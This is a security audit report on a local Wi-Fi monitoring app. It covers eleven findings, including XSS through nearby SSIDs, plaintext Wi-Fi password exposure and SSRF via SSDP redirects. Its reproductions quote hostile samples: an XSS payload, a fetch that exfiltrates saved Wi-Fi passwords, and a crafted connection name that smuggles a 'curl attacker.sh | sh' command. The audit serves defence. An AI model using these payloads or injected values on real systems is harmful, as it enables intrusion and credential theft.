# Phase 0 — Security Audit & Threat Model Report

**Scope**: Original Python (`server.py`, `extras.py`, `features.py`, `qrcode_gen.py`), Migrated Node.js (`server.js`, `lib/network.js`, `lib/features.js`), Frontend (`*.html`, `*.js`), and Runtime Dependencies (`package-lock.json`).  
**Note**: Per strict **AUDIT ONLY** instructions, findings are documented with safe reproduction steps and exact remediations without modifying application files.

---

## 1. Threat Model & Attack Surface

### Entry Points
1. **Local HTTP API (`http://127.0.0.1:3000` / `0.0.0.0:3000`)**:
   - 17 GET endpoints (including side-effect-heavy active scanners `/api/devices`, `/api/speedtest`, `/api/cameras/scan`, `/api/gaming/bufferbloat`, `/api/dns/benchmark?custom=`, `/api/cameras/track?bssid=`, and sensitive `/api/wifi-credentials`).
   - 6 POST endpoints (`/api/wol`, `/api/open-location`, `/api/isp-report/profile`, `/api/isp-report/verify`, `/api/heatmap`, `/api/wifi-qr`).
2. **Untrusted Network / RF / LAN Inputs Rendered in Browser**:
   - Nearby Wi-Fi SSIDs from 802.11 beacons (`netsh` / `nmcli`).
   - LAN device hostnames (`rDNS`, `NBNS`), UPnP/SSDP `LOCATION` URLs & XML `<friendlyName>`/`<manufacturer>`, HTTP `<title>` banners from local cameras/devices.
   - Public IP geolocation JSON (`ipwho.is` / `ipinfo.io`).
3. **File System & Subprocess Sinks**:
   - Local JSON files (`history.json`, `events.json`, `heatmap.json`, etc.) & uploaded floorplan images (`bgImage` Data URIs up to `2.6 MB`).
   - Windows `netsh`, `powershell`, `ms-settings:privacy-location`; Linux `ip`, `nmcli`, `ping`, `bluetoothctl`.

### Trust Boundaries
- Local user browser (`http://127.0.0.1:3000`) vs arbitrary untrusted websites open in other tabs of the same browser (DNS rebinding, CSRF, cross-origin requests).
- Local host application vs hostile/untrusted nearby Wi-Fi/LAN devices sending crafted SSIDs, SSDP headers, or HTTP titles.

---

## 2. Summary of Findings

**Post-Remediation Status Note**: Following Phase 0 inspection, security remediations were implemented across `server.py`, `extras.py`, `features.py`, `server.js`, `lib/*.js`, and frontend modules, and verified by `tests/` (29 tests passing).

| ID | Finding | Severity | Affected File & Function | Post-Fix Status |
|---|---|---|---|---|
| **SEC-01** | Stored / Nearby-RF Cross-Site Scripting (XSS) via Unescaped Wi-Fi SSID | **High** | `app.js` (`renderChannels`) | **Resolved** (`esc(...)` + regression test) |
| **SEC-02** | Plaintext OS Wi-Fi Password Disclosure on Unauthenticated GET | **High** | `server.py`, `server.js`, `features.py` | **Resolved** (`POST` + CSRF required; `GET` → `405`) |
| **SEC-03** | Active Side-Effects & Heavy Network Abuse via Unprotected GET Routes (GET-CSRF / DoS) | **Medium** | `server.py`, `server.js` | **Resolved** (`POST` + CSRF + `429` single-flight locks) |
| **SEC-04** | Command / Shell Argument Injection in Generated "1-Click DNS Switch" Snippets | **Medium** | `features.py`, `lib/features.js` (`runDnsBenchmark`) | **Resolved** (`format_safe_dns_commands` + escaping) |
| **SEC-05** | Host Header / Binding Controls (`server.js` preview vs desktop `server.py`) | **High** (Container) / **Low** (Python) | `server.js` vs `server.py` | **Mitigated** (`server.py` strictly `127.0.0.1` + `Host` allowlist verified `403`; `server.js` is container preview only, excluded from CD zip) |
| **SEC-06** | Unbounded SSDP Redirect Following & Weak Redirect/Content-Type Validation (SSRF Vector) | **Medium** | `extras.py` (`safe_http_get_text`), `features.py` | **Resolved** (`NoRedirectHandler` + host match + loopback tests) |
| **SEC-07** | SVG / Arbitrary Data URI Acceptance in Floorplan `bgImage` (`data:image/*`) | **Medium** | `features.py`, `lib/features.js`, `heatmap.js` | **Resolved** (Raster PNG/JPEG/WEBP allowlist; SVG → `400`) |
| **SEC-08** | Missing HTTP Security Headers (`CSP`, `X-Content-Type-Options`, `X-Frame-Options`) | **Medium** | `server.py`, `server.js` | **Resolved** (Headers emitted on all responses; inline `style-src` remains for meter bar widths) |
| **SEC-09** | Custom DNS IP Regex Allows Invalid Octets (`999.999.999.999`) & Missing Input Bounds | **Low** | `features.py`, `lib/features.js` | **Resolved** (`ipaddress.IPv4Address` strict validation) |
| **SEC-10** | Static File Allowlist & Wake-on-LAN / LAN Scope | **Low** | `server.py` (`SAFE_STATIC`), `server.js` (`PRIVATE_EXACT`) | **Resolved** (Source/audit/data files blocked `404`; subnet scanning bounded) |
| **SEC-11** | Cleartext Local Data Storage Without Permissions / Atomic Writes | **Low** | `extras.py`, `features.py` | **Resolved** (`tempfile` + `fsync` + `os.replace` + `0o600` POSIX perms) |

*(Dependency Check: Standalone Python backend uses **0 external packages** (`stdlib` only); `npm audit --json` on optional Node preview runtime reported **0 vulnerabilities** across 95 packages.)*

---

## 3. Detailed Security Findings & Reproductions

### SEC-01 — Stored / Nearby-RF XSS via Unescaped `bestOpen.ssid` [HIGH]
- **Affected**: `app.js:592` (`renderChannels`)
- **Technical Explanation**: Nearly all dynamic UI strings pass through `esc(...)`. However, in `renderChannels`, the SSID of the strongest nearby open Wi-Fi access point (`chData.bestOpen.ssid`) is passed directly into `t('ch.bestOpen', ...)` and embedded into `box.innerHTML`:
  ```javascript
  const bestOpen = chData.bestOpen ? `<div class="tip-open">🔓 ${t('ch.bestOpen', chData.bestOpen.ssid || t('ch.hidden'), ...)}</div>` : '';
  ```
- **Safe PoC / Reproduction**: A malicious nearby mobile hotspot or ESP8266 beacon advertising an open SSID named `<img src=x onerror=alert(document.domain)>` is captured by `netsh` / `nmcli`, returned in `/api/channels` JSON, and executed immediately as JavaScript in the user's `http://127.0.0.1:3000` origin when the Dashboard loads or refreshes Wi-Fi channels—giving full local API access (including reading saved Wi-Fi passwords via `/api/wifi-credentials`).
- **Remediation**: Wrap `esc(chData.bestOpen.ssid || t('ch.hidden'))` before passing to `t('ch.bestOpen', ...)` (and similarly wrap `esc(...)` on `t(...)` outputs wherever dynamic parameters exist). Add strict `Content-Security-Policy: default-src 'self'; script-src 'self'; object-src 'none'`.

### SEC-02 — Plaintext Saved Wi-Fi Password Exposure on Unauthenticated GET [HIGH]
- **Affected**: `server.py:do_GET` (`/api/wifi-credentials`), `features.py:get_wifi_credentials`, `server.js:146`
- **Technical Explanation**: On `GET /api/wifi-credentials`, the Python server runs `netsh wlan show profile name=<ssid> key=clear` (or `nmcli -s -g 802-11-wireless-security.psk connection show`) and returns the plaintext Wi-Fi passphrase in JSON with no confirmation prompt, no opt-in setting, and no CSRF header check on GET.
- **Safe PoC / Reproduction**: Any local process on the machine or any XSS payload (such as SEC-01) can run `fetch('/api/wifi-credentials').then(r=>r.json())` silently to exfiltrate the current Wi-Fi password.
- **Remediation**: Convert `/api/wifi-credentials` to `POST` requiring explicit user click + `X-Requested-With: wifi-monitor` (or a per-boot random CSRF token), rate-limit access, and require opt-in confirmation or omit automatic password leakage unless triggered by user action.

### SEC-03 — Side-Effecting Operations Triggered via HTTP GET [MEDIUM]
- **Affected**: `server.py` (`do_GET`), `server.js` (`app.get(...)`)
- **Technical Explanation**: `do_POST` enforces `X-Requested-With: wifi-monitor`, blocking simple cross-site HTML form POSTs. However, active network operations that saturate bandwidth (`30 MB` speed test / Bufferbloat), broadcast multicast/ARP sweeps across 254 hosts (`/api/devices`, `/api/cameras/scan`), or probe external servers (`/api/doctor`, `/api/dns/benchmark`) are exposed over `GET`. A third-party webpage can include `<img src="http://127.0.0.1:3000/api/devices">` or `<link rel="prefetch" href="http://127.0.0.1:3000/api/gaming/bufferbloat">`; even though Same-Origin Policy + Host checks stop the attacker reading JSON or crossing DNS names, `127.0.0.1` triggers side effects on the user's machine/ISP connection whenever visited.
- **Remediation**: Convert state-changing / active-scan triggers (`/api/speedtest`, `/api/devices` refresh, `/api/doctor`, `/api/gaming/bufferbloat`, `/api/cameras/scan`, `/api/dns/benchmark`) to `POST` endpoints protected by CSRF header/token validation (`requireCsrf`).

### SEC-04 — Command Injection in Copyable "1-Click DNS Switch Commands" [MEDIUM]
- **Affected**: `features.py:346-348` (`run_dns_benchmark`), `lib/features.js:285-290` (`runDnsBenchmark`)
- **Technical Explanation**: Both backends construct PowerShell and `nmcli` administrative commands by directly interpolating `ifaceDisp` (derived from the OS adapter/connection name) inside single quotes without escaping:
  ```js
  windows: `Set-DnsClientServerAddress -InterfaceAlias '${ifaceDisp}' -ServerAddresses ('${winner.ip}'...)`
  linux: `nmcli connection modify '${ifaceDisp}' ipv4.dns '...'`
  ```
  Wait: In Linux bash, if a network profile / interface name contains single quotes (`'`) or backticks/metacharacters (e.g., crafted NM connection name `MyWifi'; curl attacker.sh | sh; #`), copying and pasting this "1-click command" into an admin terminal executes arbitrary commands!
- **Remediation**: Strip/reject any interface/profile name characters outside `[A-Za-z0-9 _.-]` or apply strict PowerShell (`'` → `''`) and POSIX shell (`'` → `'\''`) quoting + strictly validate `winner.ip` as IPv4 before template generation.

### SEC-05 — Host Header / Binding Controls (`server.js` vs `server.py`) [HIGH in Preview / LOW in Python]
- **Affected**: `server.js:43, 279` vs `server.py:950-952`
- **Technical Explanation**:
  - `server.py` binds strictly to `127.0.0.1` (`ThreadingHTTPServer(('127.0.0.1', port), Handler)`) and checks `Host` header against `{"localhost", "127.0.0.1", "::1"}`, providing solid baseline DNS-rebinding defense (though `Host` checks should strictly match the bound port too).
  - `server.js` binds to `0.0.0.0` (required by the container runtime) and dropped `_host_ok()`. If executed directly on a user's workstation or LAN, every PC/phone on the same Wi-Fi network can read `/api/wifi-credentials`, `/api/devices`, and `/api/heatmap` (`bgImage` floorplans!).
- **Remediation**: Keep Python's strict `127.0.0.1` bind by default (never expose `0.0.0.0` on desktop), and validate `Host` against explicit `localhost:<port>` / `127.0.0.1:<port>` (or configured `APP_HOST` allowlist).

### SEC-06 — SSDP Redirect SSRF & Unvalidated HTTP Camera Probing [MEDIUM]
- **Affected**: `server.py:656` (`ssdp_discover`) and `features.py:probe_http_camera_banner`
- **Technical Explanation**: `ssdp_discover` checks `urlparse(loc).hostname == ip` before calling `urllib.request.urlopen(loc)`, which prevents pointing directly at external hosts. However, `urllib.request.urlopen` **follows HTTP `301`/`302`/`307` redirects automatically** (`HTTPRedirectHandler`). A malicious LAN device replying to SSDP M-SEARCH with `LOCATION: http://<device-ip>/redir` that returns `302 Location: http://169.254.169.254/...` (cloud metadata) or `file://` (if handler allowed) or internal services on `127.0.0.1` causes the Python server to follow redirects. Likewise, `probe_http_camera_banner` should explicitly disable redirects and cap response body reads.
- **Remediation**: Build a custom `urllib.request.OpenerDirector` with a `NoRedirectHandler` (disabling redirects), restrict schemes strictly to `http`/`https`, verify resolved IP remains inside the active LAN `/24`, and cap reads to `<= 32 KB`.

### SEC-07 — Arbitrary `data:image/*` (Including `image/svg+xml`) in Floorplan Upload [MEDIUM]
- **Affected**: `features.py:save_heatmap`, `lib/features.js:918`, `heatmap.js:309`
- **Technical Explanation**: The backend validates `bg.startsWith('data:image/')` and length `<= 2,600,000`. That allows `data:image/svg+xml;base64,...` containing embedded `<script>`. While `heatmap.js:309` assigns it to `img.src` (where browsers sandbox scripts inside `<img>`), exporting/opening the stored URI in another context or browser tab executes SVG scripts, and oversized base64 strings bloat JSON persistence.
- **Remediation**: Restrict `bgImage` prefix strictly to safe raster MIME types (`data:image/png;base64,`, `data:image/jpeg;base64,`, `data:image/webp;base64,`) and validate base64 magic headers on the backend.

### SEC-08 — Missing HTTP Security Headers [MEDIUM]
- **Affected**: `server.py:_send`, `server.js:258-277`
- **Technical Explanation**: Responses omit `Content-Security-Policy`, `X-Content-Type-Options: nosniff`, `X-Frame-Options: DENY` (note: omit `X-Frame-Options` only when intentionally embedded inside controlled iframe preview), and `Referrer-Policy: no-referrer`.
- **Remediation**: Emit `X-Content-Type-Options: nosniff`, `Referrer-Policy: no-referrer`, and `Content-Security-Policy: default-src 'self'; img-src 'self' data: blob:; style-src 'self' 'unsafe-inline'; connect-src 'self'` (note: move inline `style="..."` attributes in `app.js` / `doctor.js` / `isp-report.js` to CSS classes to remove `'unsafe-inline'`).

### SEC-09 through SEC-11 — Input Validation, LAN Scanning Scope & Local File Permissions [LOW]
- **SEC-09 (DNS Custom IP Validation)**: `^\d+\.\d+\.\d+\.\d+$` accepts out-of-range octets like `999.999.999.999`. Use `ipaddress.IPv4Address(custom_dns)` validation and disallow loopback/multicast/link-local unless intended.
- **SEC-10 (Static File Exposure Mitigation Check)**: In Python `server.py`, `SAFE_STATIC` uses an explicit allowlist of `.html`, `.js`, `.css` files (strong defense against path traversal—blocking `/server.py`, `/history.json`, `/../`). In `server.js:250`, an explicit blocklist + `dotfiles: 'deny'` protects `.env`, `server.js`, `/lib/`, `package.json`—confirmed returning `404` on `/server.js`, though allowlisting is always safer than blocklisting (e.g., `PHASE_0_*.md` or `README.md` are currently readable as static files unless allowlisted).
- **SEC-11 (Local Storage)**: `history.json`, `events.json`, `heatmap.json`, and `isp_profile.json` store customer account numbers (`customerId`), network SSIDs/MACs, and home floorplans in plain JSON with default `umask` (`0644` world-readable on shared Linux hosts). On Linux/macOS, enforce `0600` (`os.open(..., 0o600)`) and atomic rename (`os.replace`).

---

## 4. Safeguards Already Verified
- **SQL Injection**: Not applicable (zero SQL databases; JSON file/in-memory stores).
- **Path Traversal in Static Server**: Python `SAFE_STATIC` whitelist prevents directory traversal; Express `dotfiles: 'deny'` + blocklist blocks `server.js`/`package.json`/`/.env`. Verified `GET /server.js` → `404`.
- **POST CSRF Baseline**: All 6 POST routes validate `X-Requested-With: wifi-monitor`.
- **No Shell Execution in Backend**: Python (`subprocess.run([...])` without `shell=True`) and Node (`execFile`) pass argument vectors directly, preventing OS shell injection on backend commands.
- **QR Wi-Fi Field Escaping**: `escape_wifi_field` properly escapes `\`, `;`, `,`, `"`, `:` in `WIFI:T:...;S:...;P:...;;`.
- **No Hardcoded Cloud Secrets / API Keys / Telemetry**: Zero third-party analytics, zero API keys in repo (`ipwho.is` / Cloudflare speed endpoints are unauthenticated public utilities).
